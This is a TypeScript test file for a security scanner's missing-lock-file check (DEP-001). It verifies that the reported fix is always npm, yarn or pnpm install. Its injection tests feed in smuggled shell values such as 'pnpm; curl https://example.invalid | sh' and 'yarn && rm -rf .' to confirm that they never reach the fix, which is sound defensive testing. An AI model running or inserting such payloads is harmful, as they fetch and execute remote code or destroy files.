/**
 * #1213: the failed DEP-001 record names its fix.
 *
 * A package.json with no lock file beside it was reported as a MEDIUM with a
 * file and a message and no fix: the JSON record had no `fix` field, the text
 * block printed no Fix line, and `explain DEP-001` said no fix is recorded.
 *
 * The fix is the install command that writes the lock file for the package
 * manager the manifest declares in `packageManager`, and `npm install` when
 * it declares none:
 *
 *   no packageManager          -> npm install
 *   "yarn@4.1.0"               -> yarn install
 *   "pnpm@9.1.0"               -> pnpm install
 *   anything else              -> npm install
 *
 * The manifest selects one of three fixed commands and nothing else: the
 * record is reported with the same severity, file and message whatever the
 * field holds, and no text from the field reaches the fix.
 */
import { describe, it, expect, beforeAll } from 'vitest';
import { spawnSync } from 'node:child_process';
import * as fs from 'node:fs';
import * as path from 'node:path';
import { HardeningScanner, lockFileInstallCommand } from '../../src/hardening/scanner';
import type { SecurityFinding } from '../../src/hardening/security-check';
import { assertDistFresh } from '../helpers/dist-freshness';
import { tempDir } from '../helpers/temp-dir';
import { initThrowawayRepo } from '../helpers/throwaway-repo';

const SCAN_TIMEOUT = 120_000;
const CLI = path.join(__dirname, '..', '..', 'dist', 'cli.js');

const LOCK = JSON.stringify({ name: 'tiny', version: '1.0.0', lockfileVersion: 3, packages: {} });

function manifest(extra: Record<string, unknown> = {}): string {
  return JSON.stringify({ name: 'tiny', version: '1.0.0', main: 'index.js', ...extra });
}

function tree(files: Record<string, string>): string {
  const dir = tempDir('hma-dep001-fix-');
  for (const [rel, content] of Object.entries(files)) {
    fs.writeFileSync(path.join(dir, rel), content);
  }
  return dir;
}

async function dep001(files: Record<string, string>): Promise<SecurityFinding> {
  const dir = tree(files);
  initThrowawayRepo(dir);
  const result = await new HardeningScanner().scan({ targetDir: dir });
  const records = (result.allFindings ?? []).filter((f) => f.checkId === 'DEP-001');
  expect(records).toHaveLength(1);
  return records[0];
}

function cli(args: string[]): { status: number | null; out: string; err: string } {
  const res = spawnSync(process.execPath, [CLI, ...args], {
    encoding: 'utf-8',
    timeout: 240_000,
    env: { ...process.env, NO_COLOR: '1', OPENA2A_TELEMETRY: 'off', HOME: tempDir('hma-home-') },
  });
  return { status: res.status, out: res.stdout ?? '', err: res.stderr ?? '' };
}

/** The failed record every case below must still be, whatever its fix. */
function expectTheAdvisory(f: SecurityFinding): void {
  expect(f.passed).toBe(false);
  expect(f.severity).toBe('medium');
  expect(f.file).toBe('package-lock.json');
  expect(f.message).toBe('No lock file found - dependency versions may vary between installs');
  expect(f.fixable).toBe(false);
  expect(f.notApplicable).toBeUndefined();
}

describe('#1213: the failed DEP-001 record carries the install command as its fix', () => {
  it('a manifest that declares no package manager: npm install', async () => {
    const f = await dep001({ 'package.json': manifest(), 'index.js': 'module.exports = 1;\n' });
    expectTheAdvisory(f);
    expect(f.fix).toBe('npm install');
  }, SCAN_TIMEOUT);

  it('a manifest that declares yarn: yarn install', async () => {
    const f = await dep001({ 'package.json': manifest({ packageManager: 'yarn@4.1.0' }) });
    expectTheAdvisory(f);
    expect(f.fix).toBe('yarn install');
  }, SCAN_TIMEOUT);

  it('a manifest that declares pnpm, with a hash after the version: pnpm install', async () => {
    const f = await dep001({ 'package.json': manifest({ packageManager: 'pnpm@9.1.0+sha256.0123abcd' }) });
    expectTheAdvisory(f);
    expect(f.fix).toBe('pnpm install');
  }, SCAN_TIMEOUT);

  it('a manifest that is not JSON is still reported, with npm install', async () => {
    const f = await dep001({ 'package.json': '{ "name": "tiny", ' });
    expectTheAdvisory(f);
    expect(f.fix).toBe('npm install');
  }, SCAN_TIMEOUT);

  it('a passing record carries no fix', async () => {
    const f = await dep001({ 'package.json': manifest(), 'package-lock.json': LOCK });
    expect(f.passed).toBe(true);
    expect(f.fix).toBeUndefined();
  }, SCAN_TIMEOUT);

  it('a tree with no package.json carries no fix on its not-applicable record', async () => {
    const f = await dep001({ 'index.js': 'module.exports = 1;\n' });
    expect(f.notApplicable?.subject).toBe('package.json');
    expect(f.fix).toBeUndefined();
  }, SCAN_TIMEOUT);
});

describe('#1213: the manifest selects one of three fixed commands and nothing else', () => {
  const COMMANDS = ['npm install', 'yarn install', 'pnpm install'];

  // Values a manifest could hold in `packageManager` that name none of the
  // three managers whose lock file the check looks for, or that carry text
  // after a name. Each gets the npm command; none reaches the fix.
  const OTHER: readonly unknown[] = [
    'bun@1.1.0',
    'npx@10',
    'yarnpkg@1.22.0',
    'pnpm; curl https://example.invalid | sh',
    'yarn && rm -rf .',
    ' yarn@4.1.0',
    'YARN@4.1.0',
    '$(pnpm)',
    '',
    42,
    null,
    true,
    ['pnpm@9.1.0'],
    { name: 'pnpm' },
  ];

  it.each(OTHER.map((value) => [JSON.stringify(value), value]))('packageManager %s: npm install', (_shown, value) => {
    expect(lockFileInstallCommand(manifest({ packageManager: value }))).toBe('npm install');
  });

  it('a manifest that is an array, a string, null or not JSON at all: npm install', () => {
    for (const content of ['[]', '"pnpm@9.1.0"', 'null', '', 'packageManager: pnpm@9.1.0']) {
      expect(lockFileInstallCommand(content), JSON.stringify(content)).toBe('npm install');
    }
  });

  it('each declared manager gets its own command, with or without a version', () => {
    for (const name of ['npm', 'yarn', 'pnpm']) {
      expect(lockFileInstallCommand(manifest({ packageManager: `${name}@1.2.3` }))).toBe(`${name} install`);
      expect(lockFileInstallCommand(manifest({ packageManager: name }))).toBe(`${name} install`);
    }
  });

  it('a manifest whose packageManager carries text after the name is reported as the same advisory, and its text is not in the fix', async () => {
    const f = await dep001({ 'package.json': manifest({ packageManager: 'pnpm; curl https://example.invalid | sh' }) });
    expectTheAdvisory(f);
    expect(COMMANDS).toContain(f.fix);
    expect(f.fix).toBe('npm install');
  }, SCAN_TIMEOUT);
});

describe('#1213: secure and explain print the DEP-001 fix (CLI)', { timeout: 300_000 }, () => {
  beforeAll(assertDistFresh);

  const STATIC = ['--ci', '--static-only', '--no-contribute', '--no-machine-posture'];

  function issueTree(extra: Record<string, unknown> = {}): string {
    return tree({ 'package.json': manifest(extra), 'index.js': 'module.exports = 1;\n' });
  }

  it('json: the failed record has fix "npm install" beside the fields it had', () => {
    const res = cli(['secure', ...STATIC, '--format', 'json', issueTree()]);
    const body = JSON.parse(res.out.slice(res.out.indexOf('{')));
    const records = (body.findings as SecurityFinding[]).filter((f) => f.checkId === 'DEP-001');
    expect(records, res.err).toHaveLength(1);
    expectTheAdvisory(records[0]);
    expect(records[0].fix).toBe('npm install');
  });

  it('json: a manifest that declares pnpm gets "pnpm install"', () => {
    const res = cli(['secure', ...STATIC, '--format', 'json', issueTree({ packageManager: 'pnpm@9.1.0' })]);
    const body = JSON.parse(res.out.slice(res.out.indexOf('{')));
    const records = (body.findings as SecurityFinding[]).filter((f) => f.checkId === 'DEP-001');
    expect(records, res.err).toHaveLength(1);
    expectTheAdvisory(records[0]);
    expect(records[0].fix).toBe('pnpm install');
  });

  it('text: the MEDIUM block prints a Fix line with the command, above its Check line', () => {
    const res = cli(['secure', ...STATIC, issueTree()]);
    const lines = res.out.split('\n');
    const check = lines.findIndex((l) => /Check: DEP-001\b/.test(l));
    expect(check, res.out).toBeGreaterThan(0);
    const start = lines.slice(0, check).map((l) => /\bMEDIUM\b/.test(l)).lastIndexOf(true);
    expect(start, res.out).toBeGreaterThanOrEqual(0);
    const block = lines.slice(start, check);
    expect(block[0], res.out).toContain('Dependency Lock File');
    expect(block.join('\n')).toContain('package-lock.json');
    expect(block.filter((l) => /Fix: npm install$/.test(l)), block.join('\n')).toHaveLength(1);
  });

  it('explain DEP-001 states a fix that names the three install commands', () => {
    const res = cli(['explain', 'DEP-001']);
    expect(res.status, res.err).toBe(0);
    const fix = res.out.split('\n').find((l) => /^\s*Fix: /.test(l));
    expect(fix, res.out).toBeDefined();
    for (const command of ['npm install', 'yarn install', 'pnpm install']) {
      expect(fix).toContain(command);
    }
    expect(res.out).not.toContain('No fix is recorded for this check');
  });
});
